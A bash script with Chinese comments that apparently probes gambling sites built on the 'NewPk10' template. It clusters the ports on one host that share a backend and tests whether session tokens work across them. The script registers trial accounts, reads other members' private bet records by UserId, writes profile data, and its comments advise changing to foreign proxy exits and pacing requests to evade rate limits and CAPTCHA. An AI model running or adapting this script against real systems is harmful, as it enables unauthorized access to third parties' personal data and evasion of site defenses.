#!/usr/bin/env bash
# NewPk10 系博彩站：同品牌多入口后端归簇 + 跨端口会话/会员库共享 判定与验证
# 前置：<HOST> 上多个端口都跑同模板 ASP.NET /NewPk10/Api.Aspx（自签证书，curl 必须 -k）
# 关键：Cid 与 UA 双绑定，同一 UA 字符串必须逐字节贯穿所有端口；每请求 >=3s
set -u
HOST="${1:?usage: $0 <HOST_IP_OR_NAME> [PORTS_A] [PORTS_B]}"
PORTS_A="${2:-8123,8169}"          # 疑似同簇的端口组 A
PORTS_B="${3:-8125,8163,8183}"     # 疑似同簇的端口组 B
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36}"
SLP="${SLP:-3.2}"
OUT="${OUT:-./cluster_$HOST}"
mkdir -p "$OUT"
API() { echo "https://$HOST:$1/NewPk10/Api.Aspx"; }
get() { curl -k -s -A "$UA" --max-time 20 "$1"; sleep "$SLP"; }
ALLP=$(echo "$PORTS_A,$PORTS_B" | tr ',' ' ')

echo "== 1) 入口指纹：首页 md5 + 证书 sha1（证书只用来区分入口，不能用来判簇）"
for p in $ALLP; do
  printf "%s home_md5=%s\n" "$p" "$(get "https://$HOST:$p/NewPk10/" | md5sum | cut -d' ' -f1)"
  printf "%s cert_sha1=%s\n" "$p" "$(echo | openssl s_client -connect "$HOST:$p" -servername "$HOST" 2>/dev/null \
    | openssl x509 -noout -fingerprint -sha1 2>/dev/null | sed 's/.*=//')"
done | tee "$OUT/fingerprint.txt"

echo "== 2) 判簇 A：聊天表 Total 相同 + data[].id 序列逐条相同 = 同一张表 = 同一后端库"
for p in $ALLP; do
  get "$(API "$p")?ac=GetChatRoom&RoomId=1&Page=1" > "$OUT/chat_r1_$p.json"
  get "$(API "$p")?ac=GetChatRoom&RoomId=2&Page=1" > "$OUT/chat_r2_$p.json"
  echo "$p r1 $(head -c 100 "$OUT/chat_r1_$p.json")"
done
python3 - "$OUT" <<'PY'
import sys,glob,os,re
d=<REDACTED>[1]
def key(f):
    t=open(f,encoding='utf-8',errors='replace').read()
    ids=re.findall(r'"id":(\d+)',t); tot=<REDACTED>(r'"Total":(\d+)',t)
    return (tot.group(1) if tot else None), tuple(ids[:10])
g={}
for f in glob.glob(os.path.join(d,'chat_r1_*.json')):
    port=os.path.basename(f)[len('chat_r1_'):-len('.json')]
    g.setdefault(key(f),[]).append(port)
for k,v in g.items():
    print('簇 := %-30s Total=%s  前10条id=%s' % (','.join(v), k[0], ','.join(k[1][:3])+'...'))
PY

echo "== 3) 判簇 B：红包榜 Top3 掩码一致 = 同一会员榜"
for p in $ALLP; do
  echo "$p rank $(get "$(API "$p")?ac=GetHomeLuckyRank" | head -c 200)"
done

echo "== 4) 跨端口会话：在 SEED 端开号，OTHER 端用同一 Cid+UA 回读同一账号"
SEED=$(echo "$PORTS_A" | cut -d, -f1)
OTHER=$(echo "$PORTS_A" | cut -d, -f2)
R=$(get "$(API "$SEED")?ac=UserRegisterTest&pass=Tst$(date +%s)")
echo "register@$SEED: $R"
CID=$(echo "$R" | sed -n 's/.*"Cid":"\([^"]*\)".*/\1/p')
if [ -z "$CID" ]; then echo "[!] 未拿到 Cid：Status:5 人机验证 / Status:1 频率限制（换出口IP，间隔>=3s）"; exit 1; fi
echo "self  @$SEED: $(get "$(API "$SEED")?ac=GetUserInfo&Cid=$CID")"
echo "cross @$OTHER: $(get "$(API "$OTHER")?ac=GetUserInfo&Cid=$CID")"
# 判据：两端 UserId/UserNick/FastKey/Balance 逐字段相同 => 同品牌会话跨端口通用

echo "== 5) 跨端口数据：同一 Cid 在两端读同一个他人 UserId 的注单"
UID_="${UID_TARGET:?先填一个聊天里泄露的真实 UserId}"
for p in "$SEED" "$OTHER"; do
  echo "$p bets: $(get "$(API "$p")?ac=GetFriendBets&Cid=$CID&UserId=$UID_&ToPage=1" | head -c 300)"
done
# 判据：两端 Status:0、Total/TotalPage 相同、BetList[].Id/BetId/BetTime 逐条一致 => 共享会员库

echo "== 6) 写侧同源：一端写头像，另一端回读同一值"
get "$(API "$SEED")?ac=UserSetAvatar&Cid=$CID&Avatar=avatar_35.png"
echo "readback@$OTHER: $(get "$(API "$OTHER")?ac=GetUserInfo&Cid=$CID")"

echo "== 7) 阴性对照（必做）：换 UA / 伪造 Cid 必须回落游客"
echo "UA-mismatch: $(curl -k -s --max-time 20 -A 'curl/8.0' "https://$HOST:$OTHER/NewPk10/Api.Aspx?ac=GetUserInfo&Cid=$CID")"
echo "fake-cid   : $(curl -k -s --max-time 20 -A "$UA" "https://$HOST:$OTHER/NewPk10/Api.Aspx?ac=GetUserInfo&Cid=<REDACTED>")"

# <REDACTED>====== 判读 / 失败原因 <REDACTED>======
# 1) 判簇不成立：Total 或前10条 id/AddTime 任一不一致 => 各端口是独立库，不要据此放大影响面
#    （实测同 IP 上 :8443 与 :8123 就是不同库，跨端口会话回落游客）
# 2) 会话不通用：换端口后 UserId:0 => 该端口独立用户库
# 3) 开号失败 Status:1/5：出口 IP 被节流或触发人机验证 => 换 socks5h 境外出口、间隔 >=3s
# 4) GetFriendBets 回 Status:3「Ta的投注记录未公开!」：受害者侧展示开关，不是鉴权，换个 UserId
# 5) 写侧多为试玩闸门（SendChatRoom => Status:3「试玩账号禁止发言!」），只有 UserSetAvatar 一类自有资料写可落库